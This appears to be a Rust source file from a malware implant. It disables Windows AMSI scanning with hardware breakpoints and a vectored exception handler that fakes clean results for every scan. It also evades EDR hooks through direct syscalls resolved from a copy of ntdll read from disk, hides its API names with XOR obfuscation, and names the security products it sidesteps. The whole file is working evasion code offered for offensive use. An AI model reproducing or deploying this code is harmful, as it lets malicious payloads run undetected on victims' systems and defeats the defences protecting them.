// evasion.rs — AMSI bypass via hardware breakpoint with direct syscalls
//
// Sets a hardware breakpoint (DR1) on AmsiScanBuffer and installs a
// Vectored Exception Handler. When AmsiScanBuffer is called, the CPU
// raises #DB before the first instruction. The VEH fakes the return
// (S_OK + AMSI_RESULT_CLEAN) and skips the function.
//
// EDR evasion over the previous version:
//   * NtSetContextThread / NtGetContextThread are invoked via DIRECT
//     syscall — the SSN is extracted from a clean copy of ntdll mapped
//     from disk (not the in-process hooked copy). The `syscall` instr
//     runs in the implant's own .text, never entering ntdll's hooked
//     NtSetContextThread stub. User-mode EDR hooks on NtSetContextThread
//     are bypassed entirely.
//   * amsi.dll is resolved with GetModuleHandleA (no LoadLibraryA) at
//     rearm time, when the CLR has already loaded it. No explicit
//     amsi.dll load that EDRs flag.
//   * AddVectoredExceptionHandler is resolved via GetProcAddress (not
//     in the IAT).
//
// No bytes are modified in amsi.dll — Sophos AmsiRegistrationProtection
// sees no VirtualProtect calls on AMSI pages.
//
// Uses DR1 (DR0 is used by etw_hwbp).

use std::ffi::c_void;
use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows::Win32::System::Memory::{
    CreateFileMappingA, MapViewOfFile, UnmapViewOfFile, FILE_MAP_READ,
    PAGE_READONLY,
};
use windows::Win32::Storage::FileSystem::{CreateFileA, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, OPEN_EXISTING};
use windows::Win32::Foundation::CloseHandle;
use windows::Win32::System::Threading::GetCurrentThreadId;

// ── Diagnostic log (remove after debugging) ─────────────────────────────────
fn dbg_log(msg: &str) {
    use std::fs::OpenOptions;
    use std::io::Write;
    let path = std::env::temp_dir().join("thorn_amsi.log");
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(&path) {
        let tid = unsafe { GetCurrentThreadId() };
        let _ = writeln!(f, "[tid={tid}] {msg}");
    }
}

// ── Compile-time XOR obfuscation ─────────────────────────────────────────────

const KEY: u8 = 0x4E;

const fn obf<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let mut out = [0u8; N];
    let mut i = 0;
    while i < N { out[i] = s[i] ^ KEY; i += 1; }
    out
}

fn dec(enc: &[u8]) -> Vec<u8> { enc.iter().map(|&b| b ^ KEY).collect() }

const OBF_AMSI:        [u8; 9]  = obf(b"amsi.dll\0");
const OBF_AMSI_FN:     [u8; 15] = obf(b"AmsiScanBuffer\0");
const OBF_K32:         [u8; 13] = obf(b"kernel32.dll\0");
const OBF_ADD_VEH:     [u8; 28] = obf(b"AddVectoredExceptionHandler\0");
const OBF_NT_PATH:     [u8; 30] = obf(b"C:\\Windows\\System32\\ntdll.dll\0");
const OBF_NT_GET_CTX:  [u8; 19] = obf(b"NtGetContextThread\0");
const OBF_NT_SET_CTX:  [u8; 19] = obf(b"NtSetContextThread\0");
const OBF_NT_DLL:      [u8; 10] = obf(b"ntdll.dll\0");

// ── AMD64 CONTEXT offsets ────────────────────────────────────────────────────

const CTX_SIZE:   usize = 0x4D0;
const OFF_FLAGS:  usize = 0x030;
const OFF_DR1:    usize = 0x050; // DR1 — DR0 (0x048) is used by etw_hwbp
const OFF_DR7:    usize = 0x070;
const OFF_RAX:    usize = 0x078;
const OFF_RSP:    usize = 0x098;
const OFF_RIP:    usize = 0x0F8;

const CONTEXT_DEBUG_REGISTERS: u32 = 0x0010_0010;

// ── Global: AmsiScanBuffer address for VEH ───────────────────────────────────

static mut AMSI_ADDR: u64 = 0;

// ── VEH handler ──────────────────────────────────────────────────────────────
//
// AmsiScanBuffer(HAMSICONTEXT, PVOID, ULONG, LPCWSTR, HAMSISESSION, AMSI_RESULT*)
//   rcx, rdx, r8, r9, [rsp+0x28], [rsp+0x30]
// We set *result = AMSI_RESULT_CLEAN (0) and return S_OK (0).

unsafe extern "system" fn amsi_veh(info: *mut c_void) -> i32 {
    let ptrs   = info as *const *const u8;
    let record = *ptrs;
    let ctx    = *ptrs.add(1) as *mut u8;

    let code = *(record as *const u32);
    let rip  = *(ctx.add(OFF_RIP) as *const u64);

    // Diagnostic: log EVERY #DB exception so we can see if the BP fires at all.
    if code == 0x8000_0004 {
        dbg_log(&format!("VEH #DB rip={:#x} amsi={:#x} match={}", rip, AMSI_ADDR, rip == AMSI_ADDR));
    }

    if code == 0x8000_0004 && rip == AMSI_ADDR {
        dbg_log(&format!("VEH HIT code={:#x} rip={:#x} amsi={:#x}", code, rip, AMSI_ADDR));
        *(ctx.add(OFF_RAX) as *mut u64) = 0;

        let rsp = *(ctx.add(OFF_RSP) as *const u64);
        let result_ptr = *(((rsp + 0x30) as *const u64) as *const *mut u32);
        if !result_ptr.is_null() {
            *result_ptr = 0;
        }

        *(ctx.add(OFF_RIP) as *mut u64) = *(rsp as *const u64);
        *(ctx.add(OFF_RSP) as *mut u64) = rsp + 8;

        return -1; // EXCEPTION_CONTINUE_EXECUTION
    }
    0
}

// ── Clean ntdll SSN extraction ───────────────────────────────────────────────
//
// Map ntdll from disk (the on-disk copy has no EDR hooks), walk its export
// table to find the Nt* function, and read the syscall service number from
// the function's first instructions:
//   4C 8B D1            mov r10, rcx
//   B8 SSN SSN SSN SSN  mov eax, SSN     ← SSN at offset +3, 4 bytes LE
//
// Maps, extracts, and unmaps in one call so no handle leaks.

unsafe fn get_nt_ssn(func_name_enc: &[u8]) -> Option<u32> {
    let path = dec(&OBF_NT_PATH);
    let h_file = CreateFileA(
        PCSTR(path.as_ptr()),
        0x8000_0000, // GENERIC_READ
        FILE_SHARE_READ,
        None,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        None,
    ).ok()?;
    dbg_log("ssn: ntdll file opened");

    let h_map = CreateFileMappingA(h_file, None, PAGE_READONLY, 0, 0, PCSTR::null()).ok()?;
    let view = MapViewOfFile(h_map, FILE_MAP_READ, 0, 0, 0);
    let _ = CloseHandle(h_map);
    let _ = CloseHandle(h_file);
    if view.Value.is_null() { dbg_log("ssn: MapViewOfFile null"); return None; }

    let base = view.Value as *const u8;
    let name = dec(func_name_enc);
    let rva = export_rva(base, &name);
    dbg_log(&format!("ssn: export_rva={:#x}", rva));
    let ssn = if rva != 0 { read_ssn(base, rva) } else { None };
    dbg_log(&format!("ssn: extracted={:?}", ssn));
    let _ = UnmapViewOfFile(view);
    ssn
}

/// Walk a mapped PE's export table and return the RVA of `name`, or 0.
unsafe fn export_rva(base: *const u8, name: &[u8]) -> u32 {
    // DOS header
    if *(base as *const u16) != 0x5A4D { return 0; }
    let e_lfanew = *(base.add(0x3C) as *const i32) as usize;
    let nt = base.add(e_lfanew);
    // PE\0\0
    if *(nt as *const u32) != 0x0000_4550 { return 0; }
    // Export directory RVA/size at optional header offset 0x70 (PE32+)
    let export_rva_off = e_lfanew + 0x88;
    let export_dir_rva = *(base.add(export_rva_off) as *const u32);
    if export_dir_rva == 0 { return 0; }

    let exp = base.add(export_dir_rva as usize);
    let num_names = *(exp.add(0x18) as *const u32) as usize;
    let names_rva = *(exp.add(0x20) as *const u32);
    let ordinals_rva = *(exp.add(0x24) as *const u32);
    let funcs_rva = *(exp.add(0x1C) as *const u32);

    let names = base.add(names_rva as usize) as *const u32;
    let ordinals = base.add(ordinals_rva as usize) as *const u16;
    let funcs = base.add(funcs_rva as usize) as *const u32;

    // name is null-terminated; compare without the trailing \0
    let target = &name[..name.len().saturating_sub(1)];
    for i in 0..num_names {
        let name_rva = *names.add(i);
        let name_ptr = base.add(name_rva as usize);
        // strcmp
        let mut j = 0usize;
        loop {
            let a = *name_ptr.add(j);
            let b = if j < target.len() { target[j] } else { 0 };
            if a != b { break; }
            if a == 0 {
                // full match
                let ord = *ordinals.add(i) as usize;
                return *funcs.add(ord);
            }
            j += 1;
        }
    }
    0
}

/// Extract the SSN (u32) for an Nt* function from a mapped clean ntdll.
unsafe fn read_ssn(base: *const u8, func_rva: u32) -> Option<u32> {
    let func = base.add(func_rva as usize);
    // Expect: 4C 8B D1 B8 <ssn>
    if *(func as *const u8) != 0x4C || *func.add(1) != 0x8B || *func.add(2) != 0xD1 { return None; }
    if *func.add(3) != 0xB8 { return None; }
    Some(*(func.add(4) as *const u32))
}

// ── Direct syscall stubs ─────────────────────────────────────────────────────
//
// Issue the syscall instruction from our own .text. The SSN comes from the
// clean ntdll, so even if the in-process ntdll is hooked, we never call
// into it. The kernel sees a normal syscall with a valid return address
// inside the implant.

unsafe fn nt_get_context_thread_syscall(handle: usize, ctx: *mut u8) -> i32 {
    let ssn = match get_nt_ssn(&OBF_NT_GET_CTX) { Some(s) => s, None => return -1 };
    let mut ret: u32 = ssn;
    std::arch::asm!(
        "syscall",
        inout("rax") ret,
        in("r10") handle,
        in("rdx") ctx,
        out("rcx") _,
        out("r11") _,
        options(nostack),
    );
    ret as i32
}

unsafe fn nt_set_context_thread_syscall(handle: usize, ctx: *const u8) -> i32 {
    let ssn = match get_nt_ssn(&OBF_NT_SET_CTX) { Some(s) => s, None => return -1 };
    let mut ret: u32 = ssn;
    std::arch::asm!(
        "syscall",
        inout("rax") ret,
        in("r10") handle,
        in("rdx") ctx,
        out("rcx") _,
        out("r11") _,
        options(nostack),
    );
    ret as i32
}

// ── Entry points ─────────────────────────────────────────────────────────────

pub fn evade() {
    unsafe { let _ = setup(); }
}

pub fn rearm() {
    unsafe { let _ = rearm_dr1(); }
}

// Current-thread pseudo-handle (-2 = 0xFFFFFFFFFFFFFFFE)
const CURRENT_THREAD: usize = !1;

unsafe fn setup() -> windows::core::Result<()> {
    // Install the VEH (first = 1 → called before any other handler).
    let k32_name = dec(&OBF_K32);
    let h_k32 = GetModuleHandleA(PCSTR(k32_name.as_ptr()))?;
    let add_veh_name = dec(&OBF_ADD_VEH);
    type FnAddVeh = unsafe extern "system" fn(u32, unsafe extern "system" fn(*mut c_void) -> i32) -> *mut c_void;
    let add_veh: FnAddVeh = std::mem::transmute(
        GetProcAddress(h_k32, PCSTR(add_veh_name.as_ptr()))
            .ok_or_else(windows::core::Error::from_win32)?,
    );
    let veh = add_veh(1, amsi_veh);
    dbg_log(&format!("setup: VEH installed handle={:#x}", veh as usize));
    Ok(())
}

unsafe fn rearm_dr1() -> windows::core::Result<()> {
    // Resolve AmsiScanBuffer via GetModuleHandleA (no LoadLibraryA —
    // at rearm time the CLR has already loaded amsi.dll).
    let amsi_name = dec(&OBF_AMSI);
    let h_amsi = match GetModuleHandleA(PCSTR(amsi_name.as_ptr())) {
        Ok(h) => { dbg_log(&format!("rearm: amsi.dll loaded handle={:#x}", h.0 as usize)); h },
        Err(_) => { dbg_log("rearm: amsi.dll NOT loaded yet — returning early"); return Ok(()); }
    };
    let amsi_fn = dec(&OBF_AMSI_FN);
    let amsi_addr = match GetProcAddress(h_amsi, PCSTR(amsi_fn.as_ptr())) {
        Some(p) => p as u64,
        None => { dbg_log("rearm: AmsiScanBuffer NOT found"); return Ok(()); }
    };
    dbg_log(&format!("rearm: AmsiScanBuffer={:#x}", amsi_addr));
    AMSI_ADDR = amsi_addr;

    // Dump first 16 bytes of AmsiScanBuffer to detect inline hooks.
    let mut bytes = [0u8; 16];
    let src = amsi_addr as *const u8;
    for i in 0..16 { bytes[i] = *src.add(i); }
    dbg_log(&format!("amsi bytes: {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x}",
        bytes[0], bytes[1], bytes[2], bytes[3], bytes[4], bytes[5], bytes[6], bytes[7],
        bytes[8], bytes[9], bytes[10], bytes[11], bytes[12], bytes[13], bytes[14], bytes[15]));

    arm_all_threads(amsi_addr);
    Ok(())
}

// ── Arm DR1 on every thread in this process ─────────────────────────────────
//
// Hardware breakpoints are per-thread. The CLR's AMSI integration calls
// AmsiScanBuffer on a ThreadPool/managed worker thread, not the beacon
// thread that triggered rearm. We must set DR1 on ALL threads in the
// process, including ones we haven't seen yet, so the BP fires no matter
// which thread the scan happens on.
//
// We use SuspendThread → NtGetContextThread → set DR1 → NtSetContextThread
// → ResumeThread per thread (direct syscalls for the context ops). The
// current thread is armed without suspend (suspending self deadlocks).

unsafe fn arm_all_threads(amsi_addr: u64) {
    use windows::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Thread32First, Thread32Next,
        TH32CS_SNAPTHREAD, THREADENTRY32,
    };
    use windows::Win32::System::Threading::{
        OpenThread, SuspendThread, ResumeThread,
        GetCurrentProcessId, GetCurrentThreadId,
        THREAD_SUSPEND_RESUME, THREAD_GET_CONTEXT, THREAD_SET_CONTEXT,
    };

    let pid = GetCurrentProcessId();
    let cur_tid = GetCurrentThreadId();

    let snap = match CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0) {
        Ok(s) => s,
        Err(_) => { dbg_log("arm: snapshot failed"); return; }
    };

    let mut te: THREADENTRY32 = std::mem::zeroed();
    te.dwSize = std::mem::size_of::<THREADENTRY32>() as u32;

    if Thread32First(snap, &mut te).is_err() {
        dbg_log("arm: Thread32First failed");
        let _ = CloseHandle(snap);
        return;
    }

    let access = THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT;
    let mut armed = 0i32;
    let mut skipped = 0i32;

    loop {
        if te.th32OwnerProcessID == pid {
            let tid = te.th32ThreadID;
            let is_current = tid == cur_tid;
            if let Ok(h) = OpenThread(access, false, tid) {
                let handle = h.0 as usize;

                #[repr(C, align(16))]
                struct Ctx([u8; CTX_SIZE]);
                let mut ctx = Ctx([0u8; CTX_SIZE]);
                let p = ctx.0.as_mut_ptr();
                *(p.add(OFF_FLAGS) as *mut u32) = CONTEXT_DEBUG_REGISTERS;

                // Suspend other threads before touching their context.
                let mut did_suspend = false;
                if !is_current {
                    let prev = SuspendThread(h);
                    if prev != 0xFFFFFFFF { did_suspend = true; }
                }

                let get_ret = nt_get_context_thread_syscall(handle, p);
                let cur_dr1 = *(p.add(OFF_DR1) as *const u64);

                if get_ret < 0 {
                    dbg_log(&format!("arm tid={}: getctx ret={}", tid, get_ret));
                } else if cur_dr1 == amsi_addr {
                    skipped += 1;
                } else {
                    *(p.add(OFF_DR1) as *mut u64) = amsi_addr;
                    let dr7 = *(p.add(OFF_DR7) as *const u64);
                    *(p.add(OFF_DR7) as *mut u64) = (dr7 & !0x00F0_000C) | 0x0000_0004;
                    let set_ret = nt_set_context_thread_syscall(handle, p);
                    if set_ret >= 0 { armed += 1; }
                    else { dbg_log(&format!("arm tid={}: setctx ret={}", tid, set_ret)); }

                    // Read back DR1 to confirm it actually took.
                    for b in ctx.0.iter_mut() { *b = 0; }
                    *(p.add(OFF_FLAGS) as *mut u32) = CONTEXT_DEBUG_REGISTERS;
                    let _ = nt_get_context_thread_syscall(handle, p);
                    let back = *(p.add(OFF_DR1) as *const u64);
                    dbg_log(&format!("arm tid={}: setctx ret={} DR1 readback={:#x}", tid, set_ret, back));
                }

                if did_suspend { ResumeThread(h); }
                let _ = CloseHandle(h);
            }
        }
        if Thread32Next(snap, &mut te).is_err() { break; }
    }

    let _ = CloseHandle(snap);
    dbg_log(&format!("arm: armed={} skipped={} cur_tid={}", armed, skipped, cur_tid));
}
